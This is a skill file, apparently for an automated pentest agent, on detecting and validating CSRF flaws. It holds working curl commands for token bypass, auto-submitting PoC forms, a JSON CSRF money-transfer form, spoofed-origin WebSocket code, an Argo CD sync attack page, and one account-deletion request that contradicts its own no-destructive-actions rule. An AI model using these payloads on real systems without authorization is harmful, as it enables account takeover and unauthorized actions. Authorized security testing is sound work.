---
skill_id: skill.family.csrf
name: Cross-Site Request Forgery (CSRF)
version: 1.1.0
category: vulnerability_testing
family_id: csrf
phase_ids:
- P03
- P13
- P14
- P16
- P19
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: medium
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-csrf
optional_tools:
- bl-test
- curl
fallback_tools:
- bl-test
- curl
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.csrf
aliases:
- csrf
- cross site request forgery
- cross-site request forgery
- json csrf
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica csrf (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Cross-Site Request Forgery (CSRF) — Ação de estado aceita sem token anti-CSRF (ou token previsível/reusável) com cookie de sessão.

Família canônica `csrf` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.csrf`.

# When To Use

- Fase(s) primária(s): P13, P19
- Fases relacionadas: P03, P13, P14, P16, P19
- Gatilhos/aliases: csrf, cross site request forgery, cross-site request forgery, json csrf

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-csrf`

# Execution Strategy

1. checar SameSite do cookie de sessão (Lax/Strict mitigam; None exige token)
2. content-type bypass: endpoint JSON que aceita text/plain é explorável por form simples
3. token reusável entre sessões ou ausente em ação sensível = finding

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-csrf | templates CSRF | stage 1 |
| bl-test | ação de estado cross-origin | stage 2 |

# Payload Candidates

- Ver técnicas manuais acima; probes ativos usam payloads do pack operacional.

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: ação de estado executada sem token anti-CSRF
- weak: ausência de token em endpoint read-only

Política de evidência: csrf: só conta em ação de estado (POST/PUT/DELETE) autenticada

# Validation Logic

- **Sinal de confirmação**: Ação de estado aceita sem token anti-CSRF (ou token previsível/reusável) com cookie de sessão.
- **Método seguro**: Reexecutar ação sensível sem token e confirmar aceitação — ação inócua/reversível.
- **Ferramentas de confirmação**: `nuclei-csrf`, `bl-test`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.csrf": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "csrf"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.csrf) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.csrf — CSRF Risk Validation

> Fonte: `skills/vulnerability_testing/csrf.md` (superseded_by skill.family.csrf)

### Objective

Validate CSRF risk for state-changing actions using authorized test accounts, minimal impact, and explicit false-positive controls. CSRF exploits the browser's automatic inclusion of cookies — if a state-changing endpoint accepts requests without a validated anti-CSRF token or SameSite cookie policy, any website can trigger that action on behalf of an authenticated user.

### When To Use

Use when HackerOne learning or runtime memory shows:
- POST/PUT/DELETE actions for account settings (email, password, phone, 2FA)
- Payment preference or subscription changes
- OAuth authorization endpoints without `state` parameter
- Content type accepted as `application/x-www-form-urlencoded` (not just JSON)
- SameSite=None cookies or absent SameSite flag
- Missing or predictable CSRF tokens
- GET requests that trigger state changes

### Preconditions

- Target endpoint and account are in authorized scope.
- Test account or disposable object exists.
- Operation is low-impact or reversible (changing a test account's preferences).

### Offensive Reasoning

- O que essa descoberta pode permitir? A forced authenticated action by a third-party site.
- Isso pode gerar pivo? Yes, if the action changes email, password, token, integration or privileged state.
- Isso pode expor credenciais? Indirectly, when chained with account takeover or auth-flow abuse.
- Isso pode aumentar superficie? Yes, it exposes state-changing endpoints lacking browser-origin defenses.
- Isso pode virar attack path? Yes, CSRF can chain with weak session policy, open redirect, stored XSS, or OAuth flow.

Common HackerOne CSRF patterns (TOPCSRF):
- **Email change CSRF**: `POST /settings/email` accepts any origin without token → attacker page silently changes victim's email.
- **Password change CSRF**: `POST /account/password` with old+new password, no CSRF token.
- **OAuth linking CSRF**: `GET /oauth/authorize?client_id=X` without `state` → attacker can link their OAuth account to victim's profile.
- **Content-type bypass**: API accepts both JSON (`application/json`) and form (`application/x-www-form-urlencoded`) — JSON APIs sometimes lack CSRF protection assuming CORS protects them, but form submissions bypass CORS.
- **Token fixation**: CSRF token from another user's session is accepted.
- **NULL token bypass**: Sending an empty or null CSRF token is accepted.
- **Flash-based CSRF (307 redirect)**: Flash plugin follows 307 with original POST body → bypasses SameSite in legacy browsers.

### Execution Strategy

**HOW to test CSRF step by step:**

#### Step 1: Identify the state-changing request
```bash
### Capture the normal account setting change
curl -s -X POST https://target.com/settings/email \
  -H "Cookie: session=VICTIM_SESSION" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=test@test.com&csrf_token=TOKEN_VALUE" \
  -w "\n--- STATUS: %{http_code} ---\n" | tee baseline_request.txt
```

#### Step 2: Identify CSRF protection mechanisms
```bash
### Check for CSRF token in the request
### Check SameSite cookie attribute
curl -sI "https://target.com/login" | grep -i "set-cookie"
### Look for: SameSite=Strict, SameSite=Lax (protects), SameSite=None (vulnerable)

### Check for anti-CSRF headers requirement
curl -s -X POST https://target.com/settings/email \
  -H "Cookie: session=VICTIM_SESSION" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=test@test.com" \
  -w "\n--- STATUS: %{http_code} ---\n" | tee no_token_attempt.txt
```

#### Step 3: Test bypass techniques

**Test A: Missing CSRF token**
```bash
curl -s -X POST https://target.com/settings/email \
  -H "Cookie: session=VICTIM_SESSION" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=newtest@test.com" \
  -w "\n--- STATUS: %{http_code} ---\n"
### If 200/302 and email changes: CSRF confirmed
```

**Test B: Empty/null CSRF token**
```bash
curl -s -X POST https://target.com/settings/email \
  -H "Cookie: session=VICTIM_SESSION" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=newtest@test.com&csrf_token=" \
  -w "\n--- STATUS: %{http_code} ---\n"
```

**Test C: Token from different user's session**
```bash
### Get CSRF token from Account B
TOKEN_B=$(curl -s "https://target.com/settings" \
  -H "Cookie: session=ACCOUNT_B_SESSION" \
  | grep -i "csrf_token" | grep -oP 'value="\K[^"]+')

### Use Account B's token with Account A's session
curl -s -X POST https://target.com/settings/email \
  -H "Cookie: session=ACCOUNT_A_SESSION" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=newtest@test.com&csrf_token=$TOKEN_B" \
  -w "\n--- STATUS: %{http_code} ---\n"
### If accepted: CSRF token not bound to session
```

**Test D: Content-type bypass (form vs JSON)**
```bash
### If the API normally accepts JSON, try form-encoded with CORS bypass
curl -s -X POST https://target.com/api/email \
  -H "Cookie: session=VICTIM_SESSION" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=newtest@test.com" \
  -w "\n--- STATUS: %{http_code} ---\n"
### JSON APIs may not validate content-type change
```

**Test E: GET-based state change**
```bash
### If GET request triggers action
curl -s "https://target.com/settings/email?email=newtest@test.com" \
  -H "Cookie: session=VICTIM_SESSION" \
  -w "\n--- STATUS: %{http_code} ---\n"
```

#### Step 4: Verify server-side state change
```bash
curl -s "https://target.com/api/profile" \
  -H "Cookie: session=VICTIM_SESSION" | jq '.email'
### If email changed to newtest@test.com: CSRF is validated
```

#### Step 5: Build minimal PoC HTML (for reporting only)
```html
<!-- Save as csrf_poc.html — open in browser to demonstrate -->
<html>
<body>
<form id="csrf_form" action="https://target.com/settings/email" method="POST">
  <input type="hidden" name="email" value="attacker@attacker.com">
</form>
<script>document.getElementById('csrf_form').submit();</script>
</body>
</html>
```

### Tool Mapping

- curl: replay controlled requests and capture response pairs.
- curl-headers: record cookie SameSite, Origin and anti-frame headers.
- wapiti: optional passive CSRF indicator collection.
- manual_http_probe: fallback when session handling requires browser capture.

### Payload Candidates

CSRF token bypass variants:
```
csrf_token=           (empty)
csrf_token=null
csrf_token=undefined
csrf_token=WRONG_FIXED_VALUE
_token=              (try different parameter names)
authenticity_token=
```

Origin/Referer spoofing attempts:
```
Origin: https://target.com.attacker.com
Referer: https://target.com.attacker.com/
### Note: these are test probes only — browsers enforce Origin, but curl doesn't
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` through MCP. Expected evidence must include request, response, token observation and negative control. Do not run if the operation cannot be performed on test data.

### Expected Evidence

For each bypass technique tested:

- `baseline_authenticated_request`: the legitimate state-change request with valid CSRF protection.
- `bypass_technique_used`: which bypass was tested (missing token, null token, cross-session token, content-type).
- `bypass_request_response`: exact curl command and response showing the server's reaction.
- `negative_control_response`: failed invalid-session attempt proving the endpoint IS authenticated.
- `server_side_state_delta`: GET to verify whether the state change persisted (email, password hash changed, etc.).
- `samesite_cookie_state`: whether session cookie has `SameSite=Strict/Lax/None` or is absent.
- `csrf_token_presence`: whether a CSRF token was required and what bypass was effective.
- `poc_html`: minimal HTML form for the report (not for automated execution).

**HOW to confirm CSRF is validated:**
- Server-side state changed (GET /profile confirms new email/setting).
- The change succeeded WITHOUT a valid CSRF token.
- The session cookie's SameSite=None (or absent) means a cross-site form submission would include the cookie.

### Validation Logic

**HOW to validate — step by step:**

1. **Identify the state-changing endpoint** and capture the full request including all headers and body parameters.
2. **Check SameSite cookie attribute**: If `SameSite=Strict` or `Lax`, cross-site POST is blocked by modern browsers — document but severity is reduced.
3. **Test token bypass**: Remove or modify the CSRF token and send the request.
4. **Verify server-side**: Confirm the change persisted with a GET request.
5. **Run negative control**: Send the same request without a valid session — confirm it fails (proves endpoint requires auth).

Status decisions:
- `validated`: State change succeeded without valid CSRF token AND server-side confirmed AND session cookie is SameSite=None or absent. Requires all three.
- `partial`: Token bypass accepted but SameSite=Strict/Lax limits practical exploitation (browser would block cross-site form submission in modern browsers). Document with severity caveat.
- `inconclusive`: All bypasses rejected — CSRF token required and validated, or SameSite=Strict prevents exploitation.
- `blocked`: Endpoint requires destructive action; no reversible test operation exists.

**FALSE POSITIVE**: Missing CSRF token on a JSON-only API may not be exploitable if CORS is strictly configured and the endpoint rejects non-CORS form-encoded content types. Test content-type bypass before marking as validated.

### Retry Strategy

Retry by changing Origin, Referer, token value or content type. Do not repeat destructive actions; use a fresh disposable object.

#### reddelexc Techniques (2.1.0)

##### Flash 307 Redirect CSRF (Cross-Method Attack)
Flash (pre-browser block) could send POST requests with arbitrary content-type via 307 redirect:
1. Host a `.swf` file that sends a POST request.
2. Configure your server to respond with `307 Temporary Redirect` pointing to the target endpoint.
3. Browser follows 307 with the same method (POST) and body to the target.
Modern impact: some server-side redirect implementations still perform this. Test with fetch API.

##### CSRF Token Leak via CloudFlare Cache (no-cache missing)
```bash
### Check if CSRF token page is cacheable
curl -sI 'https://target.com/account/settings' | grep -i 'cache-control\|cf-cache-status\|age'
### If cf-cache-status: HIT → CSRF token cached for all users
### Attack: victim visits target.com/account/settings → attacker fetches cached response → steals token
```
Required: `no-cache, no-store` on any page containing CSRF tokens.

##### JSON CSRF (Missing Content-Type Enforcement)
```html
<form method="POST" action="https://target.com/api/action" enctype="text/plain">
  <input name='{"action":"transfer","amount":1000,"to":"attacker","x":"' value='"}'>
</form>
```
If the server accepts `text/plain` as valid JSON → CSRF without token.

##### Cross-Session CSRF Token Reuse
```bash
### Get CSRF token with session A
TOKEN=$(curl -sc cookies_a.txt 'https://target.com/settings' | grep -oP 'csrf_token" value="\K[^"]+')
### Use with session B (different user)
curl -b cookies_b.txt -d "csrf_token=$TOKEN&action=delete_account" https://target.com/account/delete
```

#### codebygk Techniques (3.0.0)

##### GitHub Enterprise Management Console CSRF Bypass ($10,000)
Admin consoles often have weaker CSRF protection or use predictable tokens:
```bash
### Step 1: access management console login page, capture CSRF token format
curl -s "https://target.com/setup" | grep -oP 'csrf[_-]token[^"]*"[^"]*"'
### Step 2: test if CSRF token is validated server-side or only client-side
### Replace token with random value and re-submit form
curl -s -X POST "https://target.com/setup/api/settings" \
  -H "Cookie: $ADMIN_SESSION" \
  -d "authenticity_token=AAAAAAAAAAAAAAAA&setting=value"
### If accepted → CSRF bypass on admin panel
### GitHub Enterprise: management console at port 8443 was missing proper CSRF check
```

##### Argo CD → Kubernetes Compromise via CSRF ($4,660)
CI/CD tools managing Kubernetes clusters are high-value CSRF targets:
```bash
### Argo CD runs at /argocd or exposed directly; check for unauthenticated pages
curl -sI "https://target.com/api/v1/settings"
### Craft CSRF page targeting Argo CD API (no SameSite cookie = CSRF viable)
cat > /tmp/csrf_poc.html << 'EOF'
<form action="https://argocd.target.com/api/v1/applications/myapp/sync" method="POST">
  <input type="hidden" name="dryRun" value="false">
</form>
<script>document.forms[0].submit()</script>
EOF
### If Argo CD cookies lack SameSite=Strict and no CSRF token on sync endpoint
### → unauthorized cluster sync/deploy
```

##### WebSocket CSRF (No Origin Validation)
WebSocket handshakes don't enforce CORS by default:
```bash
### Step 1: identify WebSocket endpoint
curl -sI "https://target.com/" | grep -i "upgrade\|websocket"
### Step 2: test if WS server validates Origin header
python3 -c "
import websocket
ws = websocket.create_connection(
    'wss://target.com/ws',
    origin='https://attacker.com'  # spoofed origin
)
ws.send('{"action":"get_user_data"}')
print(ws.recv())
ws.close()
"
### If connected and data returned → WebSocket lacks origin validation → CSRF via WS
```

### Chaining Opportunities

- CSRF + email change → account takeover path.
- CSRF + OAuth authorization → attacker-linked identity.
- CSRF + open redirect in auth flow → auth code leakage.
- CSRF + stored XSS → wormable self-replicating attack.
- CSRF + weak confirmation dialog → privilege escalation.

### False Positive Controls

- Missing session must fail (negative control).
- Invalid token should fail on properly protected implementations.
- Sensitive action must be demonstrated only on owned test data.
- Confirm SameSite cookie attribute — it affects practical exploitability.

### Post-Execution Updates

Update offensive_state, cross_phase_memory, hypothesis_engine, attack_path_engine and phase_ledger with endpoint, action, control state and evidence IDs.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: GitHub Enterprise management console CSRF bypass ($10k), Argo CD→Kubernetes CSRF ($4.6k), WebSocket CSRF via missing origin validation.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: Flash 307 CSRF, CloudFlare no-cache CSRF token leak, JSON CSRF via text/plain, cross-session token reuse from reddelexc TOPCSRF.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Content-type bypass, token fixation/null bypass, cross-session token, OAuth CSRF, SameSite impact on exploitability, GET-based CSRF from TOPCSRF.
- Added: exact curl commands per bypass technique, HOW to build PoC HTML, SameSite severity caveat, step-by-step validation logic.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
